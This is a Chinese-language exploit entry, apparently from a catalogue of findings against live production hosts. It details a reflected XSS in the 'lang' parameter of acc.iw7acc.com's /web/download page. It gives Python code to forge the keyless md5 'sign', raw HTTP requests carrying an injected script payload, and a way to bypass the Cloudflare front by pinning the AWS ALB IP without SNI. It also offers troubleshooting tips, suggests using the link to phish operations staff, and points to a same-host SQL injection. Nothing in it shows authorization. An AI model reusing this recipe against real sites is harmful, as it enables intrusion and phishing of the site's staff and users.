# acc.iw7acc.com `/web/download` 的 `lang` 零转义反射进内联 JS（反射型 XSS / JS 注入）

## 结论

生产账号 API（`cc-account-api`，PHP webman/workerman）的下载落地页
`GET /web/download` 把 query 参数 `lang` **未经任何 HTML/JS 转义**直接拼进页面内联
`<script>` 的双引号字符串：

```html
<script>
    let language = "<lang>";
    let mod = parseInt("0");
    let languageSupport = ['en', 'hi'];
</script>
```

- `lang=aa"bb` → 正文 `let language = "aa"bb";`（双引号原样落地，JS 字符串被闭合）
- `lang=";alert(1);//` → 正文 `let language = "";alert(1);//";`
  → 闭合字符串、执行任意语句、`//` 注释掉尾部；浏览器打开即执行任意 JS。

响应为 `Content-Type: text/html;charset=utf-8`，页面无登录态。
**无需任何账号 / Cookie / Token / Authorization。**

影响面限于诱导打开该下载页的浏览器（该页本身不含会话数据），故定级 **low**；
但它是可信生产域名上的一条可执行链接，可作针对运营/客服人员的钓鱼链载体
（同主机另有已确认的未授权 ORDER BY 注入，同属一条生产入口）。

分类说明：库内分类表无 xss，按既有先例（反射型 XSS 归 `auth-bypass`）归档。

## 前置条件（按重要性排序）

1. **通道是本条最关键的坑**：目标在 **AWS ALB `13.232.204.100:443`** 上，是默认证书路由
   的多虚站。必须**裸 TLS 不发 SNI**，只靠 HTTP `Host: acc.iw7acc.com` 路由到后端；
   带 SNI 时本机 TUN 会按 SNI 改写路由落到 Cloudflare，返回 `403` / `17B`
   `error code: 1006`。做法：Python `socket` + `ssl.wrap_socket`/`SSLContext.wrap_socket`
   **不传 `server_hostname`**（`check_hostname=False`），再手写 HTTP 报文。
2. 目标路由是**根级 `/web/download`**（无 `/api` 前缀；`acc.*` 这套部署的 `/agent/*` 等也是根级）。
3. 无需凭据。唯一门槛是 `sign`，而它是**无密钥 md5**，任何人可自行计算：

   ```
   params = 除 sign 外的全部 query 参数
   sign = md5( '&'.join( f'{k}={urlquote(str(v), safe="")}' for k in sorted(params) ) )
   ```

   只传 `lang` 时即 `sign = md5("lang=" + urlencode(lang))`。
   **对 URL 编码后的形态签名，不是对原文。**

## 复现步骤

### 0) 算 sign

```python
import hashlib, urllib.parse
v = '";alert(1);//'
q = urllib.parse.quote(v, safe='')            # %22%3Balert%281%29%3B%2F%2F
print(q)
print(hashlib.md5(('lang=' + q).encode()).hexdigest())
# ff014027e8db8e4884cea54d9548cb89
```

对照值（均已本地复算）：

| params | sign |
|---|---|
| （空） | `d41d8cd98f00b204e9800998ecf8427e` |
| `lang=aa%22bb` | `edfa3d8e18db240d8b188f5e1b211446` |
| `lang=%22%3Balert%281%29%3B%2F%2F` | `ff014027e8db8e4884cea54d9548cb89` |
| `mod=1` | `4562efa700016b5eb39941b9c9d05a9f` |

### 1) 基线

```http
GET /web/download?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc.iw7acc.com
Connection: close
```

实测：`HTTP/1.1 200 OK`，`Content-Type: text/html;charset=utf-8`，`12737B`，
正文含 `let language = "en";`、`let mod = parseInt("0");`。

### 2) 证明引号未转义

```http
GET /web/download?lang=aa%22bb&sign=edfa3d8e18db240d8b188f5e1b211446 HTTP/1.1
Host: acc.iw7acc.com
Connection: close
```

实测：`200` / `12740B`，正文 `let language = "aa"bb";` —— 双引号原样落地。

### 3) 可执行载荷

```http
GET /web/download?lang=%22%3Balert%281%29%3B%2F%2F&sign=ff014027e8db8e4884cea54d9548cb89 HTTP/1.1
Host: acc.iw7acc.com
Connection: close
```

实测：`200` / `12748B`，正文：

```html
let language = "";alert(1);//";
```

浏览器打开同 URL 即执行 `alert(1)`。

### 4) 阴性对照（必做，证明反射点只有 lang）

```http
GET /web/download?mod=1&sign=4562efa700016b5eb39941b9c9d05a9f HTTP/1.1
Host: acc.iw7acc.com
Connection: close
```

实测：`200` / `12737B` / `sha1=9fe821bd23bf`，与基线**逐字节相同**，正文仍是
`let mod = parseInt("0");`。`lang={{7*7}}` 与 `lang=${{7*7}}` 均原样回显（无模板/表达式求值），
`id=1`、`id=1'` 也与基线逐字节同 → 只有 `lang` 参与渲染。

## 判据表

| 实验 | 期望 | 判定 |
|---|---|---|
| `?sign=md5("")` | `200` / `12737B` / `let language = "en";` | 基线可达 |
| `lang=aa"bb` + 正确 sign | `200` / `12740B` / `let language = "aa"bb";` | 引号未转义 |
| `lang=";alert(1);//` + 正确 sign | `200` / `text/html` / `let language = "";alert(1);//";` | **XSS 成立** |
| `mod=1` / `id=1` / `id=1'` + 正确 sign | 与基线逐字节相同 | 反射点仅 `lang` |
| `lang` 被转义成 `&quot;` / `\u0022` | 字符串不能闭合 | 该实例已修补，结论不成立 |
| 响应非 `text/html` | 浏览器不按 HTML 解析 | 不成立 |

## 失败时的常见原因（排查顺序）

1. **`403` + `17B` + `error code: 1006`**：TLS 发了 SNI，被打到 Cloudflare。
   改为裸 socket + `wrap_socket` 不传 `server_hostname`，钉 `13.232.204.100:443`，
   只靠 `Host: acc.iw7acc.com` 路由。
2. **`200` 但正文里 `"`/`;` 被转义**：该实例已修补，别换 payload 硬试。
3. **`88B` 或 `{"code":90,...}` 一类的签名错误**：sign 算的是原文或漏了 URL 编码；
   必须 `md5("lang=" + urlencode(value))`，`"` `;` `/` `(` `)` 全部编码。
4. **`200` 但页面里没有 `let language`**：路由或虚站不对。确认根级 `/web/download`
   （不是 `/api/web/download`），Host 必须是 `acc.iw7acc.com`。
5. **想直接接管会话**：该下载页无登录态，本漏洞只提供客户端 JS 执行上下文；
   页面自身读不到会话 cookie，报告别写成"会话窃取/账号接管"。

## 与已有条目的关系

- `nb9game-share-web-index-lang-reflected-xss-inline-script`（id 656）：
  **同一套 `cc-account-api` 代码、同一个 sink（`let language = "<lang>";`）、同一 sign 规则**，
  但那是 `share.nb9game.org /api/web/index`（Cloudflare 前置、带 `/api` 前缀、可用代理直连）。
  本条是 `acc.iw7acc.com /web/download`（AWS ALB 虚站、根级路由、必须不发 SNI）。
  打法可直接复用 656 的 sign 计算与阴性对照思路，差异只在**通道**与**路由前缀**。
- 同主机未授权 ORDER BY 注入见 `iw7acc-acc-agent-teamdetailday-sort-sqli`（id 693），
  两者共用 `13.232.204.100:443 + 不发 SNI` 的建通道手法。